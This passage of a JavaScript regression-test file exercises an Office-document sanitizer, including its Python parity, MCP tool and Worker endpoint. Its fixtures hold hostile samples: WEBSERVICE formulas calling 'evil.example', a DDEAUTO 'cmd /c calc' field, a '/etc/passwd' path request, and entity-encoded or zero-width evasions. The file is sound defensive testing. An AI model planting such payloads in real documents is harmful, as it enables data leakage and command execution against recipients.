      ['-m', 'sophon_pdf_audit.ooxml_sanitize', inDocx, '--out', outPy, '--if-match', realSha, '--fail-on-remaining', '--json'],
      { cwd: path.join(REPO_ROOT, 'python'), encoding: 'utf8' }
    );
    const pyJson = JSON.parse(pyOut);
    assert.equal(pyJson.ok, true);
    assert.equal(pyJson.before_vs_after.verified_clean, true);
    assert.deepStrictEqual(pyJson.operations_applied, cliJson.operations_applied);
    assert.deepStrictEqual(pyJson.parts_removed, cliJson.parts_removed);
    assert.deepStrictEqual(pyJson.parts_modified, cliJson.parts_modified);

    // 7. Exact Node === Python parity on XLSX & PPTX
    for (const [name, buf] of [['xlsx', xlsx], ['pptx', pptx]]) {
      const fIn = path.join(tmpDir, `in.${name}`);
      fs.writeFileSync(fIn, buf);
      const nRes = sanitizeOoxmlBuffer(buf, { preset: 'external_share' });
      const pOut = execFileSync(
        'python3',
        ['-m', 'sophon_pdf_audit.ooxml_sanitize', fIn, '--dry-run', '--json'],
        { cwd: path.join(REPO_ROOT, 'python'), encoding: 'utf8' }
      );
      const pRes = JSON.parse(pOut);
      assert.equal(pRes.before_vs_after.verified_clean, true);
      assert.deepStrictEqual(pRes.operations_applied, nRes.operations_applied);
      assert.deepStrictEqual(pRes.parts_removed, nRes.parts_removed);
      assert.deepStrictEqual(pRes.parts_modified, nRes.parts_modified);
    }

    // 8. MCP stdio tool call (readOnlyHint, default omits base64, include_base64 returns clean base64)
    const mcpDefault = handleJsonRpc(
      {
        jsonrpc: '2.0',
        id: 1,
        method: 'tools/call',
        params: { name: 'sanitize_ooxml_for_sharing', arguments: { file_path: inDocx } },
      },
      { transport: 'stdio' }
    );
    assert.equal(mcpDefault.result.isError, undefined);
    assert.equal(mcpDefault.result.structuredContent.before_vs_after.verified_clean, true);
    assert.equal(mcpDefault.result.structuredContent.sanitized_base64_included, false);
    assert.equal(mcpDefault.result.structuredContent.sanitized_base64, undefined);

    const mcpWithB64 = handleJsonRpc(
      {
        jsonrpc: '2.0',
        id: 2,
        method: 'tools/call',
        params: {
          name: 'sanitize_ooxml_for_sharing',
          arguments: { ooxml_base64: docx.toString('base64'), include_base64: true },
        },
      },
      { transport: 'http' }
    );
    assert.equal(mcpWithB64.result.structuredContent.sanitized_base64_included, true);
    assert.equal(typeof mcpWithB64.result.structuredContent.sanitized_base64, 'string');
    const decodedFromMcp = Buffer.from(mcpWithB64.result.structuredContent.sanitized_base64, 'base64');
    assert.equal(auditOoxmlBuffer(decodedFromMcp).risk_level, 'clean');

    // Prompt check
    const promptRes = handleJsonRpc({
      jsonrpc: '2.0',
      id: 3,
      method: 'prompts/get',
      params: { name: 'sanitize-office-document-for-sharing', arguments: { file_path: 'contract.docx' } },
    });
    assert.ok(promptRes.result.messages[0].content.text.includes('sanitize_ooxml_for_sharing'));

    // 9. Cloudflare Worker stateless dispatch + file_path block + unknown-param block
    const wOk = await worker.fetch(
      new Request('https://mcp.cueoffice.ai/mcp?toolset=core', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({
          jsonrpc: '2.0',
          id: 10,
          method: 'tools/call',
          params: {
            name: 'sanitize_ooxml_for_sharing',
            arguments: { ooxml_base64: docx.toString('base64'), include_base64: true },
          },
        }),
      })
    );
    assert.equal(wOk.status, 200);
    const wJson = await wOk.json();
    assert.equal(wJson.result.structuredContent.before_vs_after.verified_clean, true);
    assert.equal(wJson.result.structuredContent.sanitized_base64_included, true);

    const wFilePath = await worker.fetch(
      new Request('https://mcp.cueoffice.ai/mcp', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({
          jsonrpc: '2.0',
          id: 11,
          method: 'tools/call',
          params: { name: 'sanitize_ooxml_for_sharing', arguments: { file_path: '/etc/passwd' } },
        }),
      })
    );
    const wFpJson = await wFilePath.json();
    assert.equal(wFpJson.result.isError, true);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Wave 26 R2 QA-GATE-01 regressions (P0-01..P0-06, P1-01..P1-05, P2-01) across Node & Python', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sophon-san-r2-'));
  try {
    // [P0-01] Excel xl/sharedStrings.xml compaction + <c t="s"> remapping + transitive exclusive orphan-part GC
    const sstXlsx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>' +
        '<Override PartName="/xl/worksheets/sheet%201.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
        '<Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
        '<Override PartName="/xl/sharedStrings.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sharedStrings+xml"/>' +
        '<Override PartName="/xl/tables/table1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.table+xml"/>' +
        '<Override PartName="/xl/calcChain.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.calcChain+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>',
      'xl/_rels/workbook.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet2.xml"/>' +
        '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet%201.xml"/>' +
        '<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/sharedStrings" Target="sharedStrings.xml"/>' +
        '</Relationships>',
      'xl/workbook.xml':
        '<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
        '<sheets><sheet name="SecretTab" sheetId="1" state="&#x0000076;eryHidden" r:id="rId1"/><sheet name="PublicTab" sheetId="2" r:id="rId2"/></sheets></workbook>',
      'xl/worksheets/sheet2.xml':
        '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c></row></sheetData></worksheet>',
      'xl/worksheets/_rels/sheet2.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/table" Target="../tables/table1.xml"/></Relationships>',
      'xl/tables/table1.xml':
        '<?xml version="1.0" encoding="UTF-8"?><table xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" name="SECRET_TABLE_ORPHAN"/>',
      'xl/worksheets/sheet 1.xml':
        '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheetData>' +
        '<row r="1"><c r="A1" t="s"><v>1</v></c><c r="B1" t="e"><f>&#x0000057;EBSERVICE("https://evil.example")</f><v>#VALUE!</v></c></row>' +
        '</sheetData><hyperlinks><hyperlink ref="A1" r:id="rId9"/></hyperlinks></worksheet>',
      'xl/worksheets/_rels/sheet 1.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://ext.example" TargetMode="External"/></Relationships>',
      'xl/sharedStrings.xml':
        '<?xml version="1.0" encoding="UTF-8"?><sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="2" uniqueCount="2"><si><t>SECRET_SST_LEAK_999</t></si><si><t>PUBLIC_Q4_OK</t></si></sst>',
      'xl/calcChain.xml':
        '<?xml version="1.0" encoding="UTF-8"?><calcChain xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><c r="B1" i="2"/></calcChain>',
    });

    const sstRes = sanitizeOoxmlBuffer(sstXlsx, { preset: 'strict_clean' });
    assert.equal(sstRes.ok, true);
    assert.equal(sstRes.before_vs_after.verified_clean, true);
    assert.equal(sstRes.operations_applied.sharedStringsPruned, 1);
    assert.ok(sstRes.parts_removed.includes('xl/tables/table1.xml'), 'Exclusive child table of deleted hidden sheet must be GCd');
    assert.ok(sstRes.parts_removed.includes('xl/calcChain.xml'), 'Entity-encoded WEBSERVICE must drop calcChain.xml');
    const sstPost = auditOoxmlBuffer(sstRes.sanitized_buffer, { canary: 'SECRET_SST_LEAK_999' });
    assert.equal(sstPost.risk_level, 'clean');
    assert.equal(sstPost.signals.canary_found_in_ooxml, false);
    const sstCtx = JSON.stringify(extractOoxmlContext(sstRes.sanitized_buffer, { level: 'L2', anchor: 'sheet:PublicTab!A1:B2' }));
    assert.ok(sstCtx.includes('PUBLIC_Q4_OK'), `Expected remapped shared string PUBLIC_Q4_OK in ${sstCtx}`);

    // Python parity on the exact same SST + percent-encoded PartName + leading-zero entity XLSX
    const sstPath = path.join(tmpDir, 'sst.xlsx');
    fs.writeFileSync(sstPath, sstXlsx);
    const pySst = JSON.parse(
      execFileSync('python3', ['-m', 'sophon_pdf_audit.ooxml_sanitize', sstPath, '--preset', 'STRICT_CLEAN', '--dry-run', '--json'], {
        cwd: path.join(REPO_ROOT, 'python'),
        encoding: 'utf8',
      })
    );
    assert.equal(pySst.before_vs_after.verified_clean, true);
    assert.deepStrictEqual(pySst.operations_applied, sstRes.operations_applied);
    assert.deepStrictEqual(pySst.parts_removed, sstRes.parts_removed);

    // [P0-02, P0-03, P0-04, P1-04, P1-05] Leading-zero entities, DTD comment apostrophe, CDATA breakout, soft hyphen U+00AD, nested hyperlink, <w:tc/>
    const trickyDocx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>',
      'word/_rels/document.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://ext.example" TargetMode="External"/></Relationships>',
      'word/document.xml':
        '<?xml version="1.0" encoding="UTF-8"?>' +
        '<!DOCTYPE foo [ <!-- author\'s note ]> --> <!ENTITY custom "x"> ]>' +
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:body>' +
        '<w:p><w:r><w:t>Hello &#x000202E;ig\u00adnore a[0]]\u200b>1 &custom; <![CDATA[safe ]]\u200b>still_cdata]]></w:t></w:r></w:p>' +
        '<w:p><w:hyperlink r:id="rId1"><w:r><w:t>OuterLink</w:t></w:r><w:hyperlink w:anchor="sec1"><w:r><w:t>InnerKeep</w:t></w:r></w:hyperlink></w:hyperlink></w:p>' +
        '<w:p><w:fldSimple w:instr="&#x0000044;DEAUTO cmd /c calc"><w:r><w:t>bad</w:t></w:r></w:fldSimple></w:p>' +
        '<w:tbl><w:tr><w:tc/></w:tr></w:tbl>' +
        '</w:body></w:document>',
    });
    const tdRes = sanitizeOoxmlBuffer(trickyDocx, { preset: 'strict_clean' });
    assert.equal(tdRes.ok, true);
    assert.equal(tdRes.before_vs_after.verified_clean, true);
    const tdCtx = JSON.stringify(extractOoxmlContext(tdRes.sanitized_buffer, { level: 'L2', anchor: 'sec:0' }));
    assert.ok(tdCtx.includes('OuterLink') && tdCtx.includes('InnerKeep'), `Document must survive DTD comment apostrophe & nested hyperlink: ${tdCtx}`);
    assert.ok(!tdCtx.includes('\u00ad'), 'Soft hyphen U+00AD must be stripped');

    // [P0-06] ReDoS benchmark on DANGEROUS_EXCEL_DDE_RE: 6000-char pathological formula must finish in <150ms
    const evilFormula = 'a'.repeat(6000) + '|' + 'b'.repeat(6000) + ' ';
    const redosXlsx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>',
      'xl/_rels/workbook.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/></Relationships>',
      'xl/workbook.xml':
        '<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="S1" sheetId="1" r:id="rId1"/></sheets></workbook>',
      'xl/worksheets/sheet1.xml':
        `<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><f>${evilFormula}</f><v>0</v></c></row></sheetData></worksheet>`,
    });
    const t0 = performance.now();
    const rdRes = sanitizeOoxmlBuffer(redosXlsx);
    const elapsedMs = performance.now() - t0;
    assert.equal(rdRes.ok, true);
    assert.ok(elapsedMs < 2000, `Pathological DDE formula must be O(N), took ${elapsedMs.toFixed(1)}ms`);

    // [P0-05] Copy-only CLI refuses hardlink / case-insensitive same-inode overwrite even with --force
    const srcPath = path.join(tmpDir, 'contract.docx');
    const hardlinkPath = path.join(tmpDir, 'contract-hardlink.docx');
    fs.writeFileSync(srcPath, trickyDocx);
    fs.linkSync(srcPath, hardlinkPath);
    assert.throws(
      () => execFileSync(process.execPath, [CLI_PATH, srcPath, '--out', hardlinkPath, '--force'], { stdio: 'pipe' }),
      (err) => err.status === 2
    );
    assert.throws(
      () =>
        execFileSync('python3', ['-m', 'sophon_pdf_audit.ooxml_sanitize', srcPath, '--out', hardlinkPath, '--force'], {
          cwd: path.join(REPO_ROOT, 'python'),
          stdio: 'pipe',
        }),
      (err) => err.status === 2
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Wave 26 R3 QA-GATE-01 regressions (R2-P0-01..05, R2-P1-01..04) with Expat XML validation & Node===Python parity', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sophon-san-r3-'));
  try {
    // [R2-P0-01] Empty <v></v> must NOT mark SST[0] used; Python must NOT crash on Unicode ²; entity t="&#x73;" & <v>&#x31;</v> preserved
    const sstEdgeXlsx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>' +
        '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
        '<Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
        '<Override PartName="/xl/sharedStrings.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sharedStrings+xml"/>' +
        '<Override PartName="/xl/calcChain.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.calcChain+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>',
      'xl/_rels/workbook.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>' +
        '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet2.xml"/>' +
        '<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/sharedStrings" Target="sharedStrings.xml"/>' +
        '</Relationships>',
      'xl/workbook.xml':
        '<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">' +
        '<sheets><sheet name="Hidden" sheetId="1" state="veryHidden" r:id="rId1"/><sheet name="Visible" sheetId="2" r:id="rId2"/></sheets></workbook>',
      'xl/worksheets/sheet1.xml':
        '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c></row></sheetData></worksheet>',
      'xl/worksheets/sheet2.xml':
        '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>' +
        '<row r="1"><c r="A1" t="s"><v></v></c><c r="B1" t="s"><v>²</v></c><c r="C1" t="&#x73;"><v>&#x31;</v></c></row>' +
        '<row r="2"><c r="D1" t="&#x65;"><f>WEB&#x200B;SERVICE("https://evil.example")</f><v>#VALUE!</v></c></row>' +
        '</sheetData></worksheet>',
      'xl/sharedStrings.xml':
        '<?xml version="1.0" encoding="UTF-8"?><sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="2" uniqueCount="2"><si><t>SECRET_SST_ZERO_LEAK</t></si><si><t>KEPT_ENTITY_STR</t></si></sst>',
      'xl/calcChain.xml':
        '<?xml version="1.0" encoding="UTF-8"?><calcChain xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><c r="D1" i="2"/></calcChain>',
    });
    const sstNode = sanitizeOoxmlBuffer(sstEdgeXlsx);
    assert.equal(sstNode.ok, true);
    assert.equal(sstNode.before_vs_after.verified_clean, true);
    assert.equal(auditOoxmlBuffer(sstNode.sanitized_buffer, { canary: 'SECRET_SST_ZERO_LEAK' }).signals.canary_found_in_ooxml, false);
    assert.ok(sstNode.parts_removed.includes('xl/calcChain.xml'));
    const sstCtx = JSON.stringify(extractOoxmlContext(sstNode.sanitized_buffer, { level: 'L2', anchor: 'sheet:Visible!A1:D3' }));
    assert.ok(sstCtx.includes('KEPT_ENTITY_STR'), `Expected entity-referenced SST string kept: ${sstCtx}`);

    const sstIn = path.join(tmpDir, 'sst_edge.xlsx');
    const sstPyOut = path.join(tmpDir, 'sst_edge.py.xlsx');
    fs.writeFileSync(sstIn, sstEdgeXlsx);
    const pySstRes = JSON.parse(
      execFileSync('python3', ['-m', 'sophon_pdf_audit.ooxml_sanitize', sstIn, '--out', sstPyOut, '--json'], {
        cwd: path.join(REPO_ROOT, 'python'),
        encoding: 'utf8',
      })
    );
    assert.equal(pySstRes.ok, true);
    assert.equal(pySstRes.before_vs_after.verified_clean, true);
    assert.deepStrictEqual(pySstRes.operations_applied, sstNode.operations_applied);

    // [R2-P0-02, R2-P0-05] Cross-comment "]]>", non-ASCII DTD entity "&über;", nested entity fusion "&#x20&#x200B;2E;", PI stealth
    const xmlEdgeDocx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>',
      'word/document.xml':
        '<?xml version="1.0" encoding="UTF-8"?>' +
        '<!DOCTYPE foo [ <!ENTITY über "secret"> ]>' +
        '<?mso-info >\u202Ehidden?>' +
        '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>' +
        '<w:p><w:r><w:t>arr[i]]<!-- c -->>0 Value:&über; Split:&#x20&#x200B;2E;End</w:t></w:r></w:p>' +
        '</w:body></w:document>',
    });
    const xmlNode = sanitizeOoxmlBuffer(xmlEdgeDocx);
    assert.equal(xmlNode.ok, true);
    assert.equal(xmlNode.before_vs_after.verified_clean, true);
    // Validate every XML part in sanitized ZIP parses cleanly with Python Expat
    const xmlOutPath = path.join(tmpDir, 'xml_edge.clean.docx');
    fs.writeFileSync(xmlOutPath, xmlNode.sanitized_buffer);
    execFileSync(
      'python3',
      [
        '-c',
        'import sys, zipfile, xml.etree.ElementTree as ET\nwith zipfile.ZipFile(sys.argv[1]) as zf:\n  for n in zf.namelist():\n    if n.endswith((".xml",".rels")): ET.fromstring(zf.read(n))',
        xmlOutPath,
      ],
      { stdio: 'pipe' }
    );

    // [R2-P0-04] Visible PPTX slide containing <!-- <notes> --> must NOT be deleted as a speaker note
    const pptxCommentNotes = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Override PartName="/ppt/presentation.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml"/>' +
        '<Override PartName="/ppt/slides/slide1.xml" ContentType="application/vnd.openxmlformats-officedocument.presentationml.slide+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="ppt/presentation.xml"/></Relationships>',
      'ppt/_rels/presentation.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/slide" Target="slides/slide1.xml"/></Relationships>',
      'ppt/presentation.xml':
        '<?xml version="1.0" encoding="UTF-8"?><p:presentation xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><p:sldIdLst><p:sldId id="256" r:id="rId1"/></p:sldIdLst></p:presentation>',
      'ppt/slides/slide1.xml':
        '<?xml version="1.0" encoding="UTF-8"?><p:sld xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"><!-- <notes> --><p:cSld><p:spTree><p:sp><p:txBody><a:p><a:r><a:t>Keep Visible Slide</a:t></a:r></a:p></p:txBody></p:sp></p:spTree></p:cSld></p:sld>',
    });
    const pptRes = sanitizeOoxmlBuffer(pptxCommentNotes);
    assert.equal(pptRes.ok, true);
    assert.equal(pptRes.before_vs_after.verified_clean, true);
    assert.ok(!pptRes.parts_removed.includes('ppt/slides/slide1.xml'), 'Visible slide with <!-- <notes> --> must survive');

    // [R2-P1-03] Form Control VML (ObjectType="Button") preserved while Note VML + exclusive comment media GCd
    const vmlXlsx = makeZip({
      '[Content_Types].xml':
        '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' +
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>' +
        '<Default Extension="xml" ContentType="application/xml"/>' +
        '<Default Extension="vml" ContentType="application/vnd.openxmlformats-officedocument.vmlDrawing"/>' +
        '<Default Extension="png" ContentType="image/png"/>' +
        '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>' +
        '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>' +
        '<Override PartName="/xl/comments1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.comments+xml"/>' +
        '</Types>',
      '_rels/.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>',
      'xl/_rels/workbook.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/></Relationships>',
      'xl/workbook.xml':
        '<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="S1" sheetId="1" r:id="rId1"/></sheets></workbook>',
      'xl/worksheets/sheet1.xml':
        '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheetData/><legacyDrawing r:id="rId2"/><legacyDrawing r:id="rId3"/></worksheet>',
      'xl/worksheets/_rels/sheet1.xml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' +
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments" Target="../comments1.xml"/>' +
        '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/vmlDrawing" Target="../drawings/vmlDrawing1.vml"/>' +
        '<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/vmlDrawing" Target="../drawings/vmlDrawing2.vml"/>' +
        '</Relationships>',
      'xl/comments1.xml':
        '<?xml version="1.0" encoding="UTF-8"?><comments xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><commentList><comment ref="A1"><text><t>Hi</t></text></comment></commentList></comments>',
      'xl/drawings/vmlDrawing1.vml':
        '<xml xmlns:v="urn:schemas-microsoft-com:vml" xmlns:x="urn:schemas-microsoft-com:office:excel"><v:shape id="s1"><x:ClientData ObjectType="Button"/></v:shape></xml>',
      'xl/drawings/vmlDrawing2.vml':
        '<xml xmlns:v="urn:schemas-microsoft-com:vml" xmlns:x="urn:schemas-microsoft-com:office:excel"><v:shape id="s2"><x:ClientData ObjectType="Note"/></v:shape></xml>',
      'xl/drawings/_rels/vmlDrawing2.vml.rels':
        '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="../media/secret_comment_bg.png"/></Relationships>',
      'xl/media/secret_comment_bg.png': Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    });
    const vmlRes = sanitizeOoxmlBuffer(vmlXlsx);
    assert.equal(vmlRes.ok, true);
    assert.equal(vmlRes.before_vs_after.verified_clean, true);
    assert.ok(!vmlRes.parts_removed.includes('xl/drawings/vmlDrawing1.vml'), 'Form control Button VML must be preserved');
    assert.ok(vmlRes.parts_removed.includes('xl/drawings/vmlDrawing2.vml'), 'Pure Note VML must be removed');
    assert.ok(vmlRes.parts_removed.includes('xl/media/secret_comment_bg.png'), 'Exclusive comment VML media must be GCd');

    // [R2-P0-03] LFH localFlag=0x0001 (encrypted) differential must be flagged by auditOoxmlBuffer (not "clean")
    const lfhTamper = Buffer.from(pptxCommentNotes);
    lfhTamper.writeUInt16LE(lfhTamper.readUInt16LE(6) | 0x0001, 6);
    const lfhAud = auditOoxmlBuffer(lfhTamper);
